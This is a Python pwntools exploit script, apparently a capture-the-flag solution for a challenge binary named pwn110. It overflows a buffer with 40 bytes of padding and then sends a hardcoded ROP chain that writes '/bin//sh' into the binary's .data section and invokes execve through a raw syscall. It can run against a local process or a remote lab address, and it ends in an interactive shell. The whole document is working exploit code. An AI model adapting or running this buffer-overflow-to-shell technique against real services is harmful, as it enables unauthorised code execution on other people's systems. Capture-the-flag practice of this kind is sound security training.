from pwn import *
import sys

fileName = "./pwn110-1644300525386.pwn110"
e = ELF(fileName)
context.arch = 'amd64'
# i386


#libc = ELF('./libc.so.6')

#shell = asm(shellcraft.sh())
#pop_rdi = next(e.search(asm('pop rdi; ret')))
#pop_rsi = next(e.search(asm('pop rsi; ret')))
#ret = next(e.search(asm('ret')))
# context.log_level = 'DEBUG'

#e.addres = leak - e.sym.main 

#printf_offset = libc.sym['printf']
#system_offset = libc.sym['system']

#rop = ROP(libc)

#pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]


if 'r' in sys.argv:
    p = remote('10.113.186.215', 9010)
else:
    p = process(fileName)



if 'd' in sys.argv:
    gdb.attach(p, '''
        b *main
    ''')
    pause()



pop_rdi       = 0x000000000040191a   # pop rdi ; ret
pop_rsi       = 0x000000000040f4de   # pop rsi ; ret
pop_rdx       = 0x000000000040181f   # pop rdx ; ret
pop_rax       = 0x00000000004497d7   # pop rax ; ret
mov_qword_rsi = 0x000000000047bcf5   # mov qword ptr [rsi], rax ; ret
syscall_ret   = 0x00000000004012d3  

data_addr = 0x00000000004c00e0       # writable address inside .data



payload = b''

payload += p64(pop_rsi) + p64(data_addr) #where to write?
payload += p64(pop_rax) + b'/bin//sh' # what to write
payload += p64(mov_qword_rsi) 


payload += p64(pop_rsi) + p64(data_addr + 8)
payload += p64(pop_rax) + p64(0)
payload += p64(mov_qword_rsi)

# execve(data_addr, data_addr+8, data_addr+8)
payload += p64(pop_rdi) + p64(data_addr)
payload += p64(pop_rsi) + p64(data_addr + 8)
payload += p64(pop_rdx) + p64(data_addr + 8)
payload += p64(pop_rax) + p64(59) # 59 measn execve

payload += p64(syscall_ret)


payload = b'A' * 40 + payload


p.sendline(payload)
p.interactive()

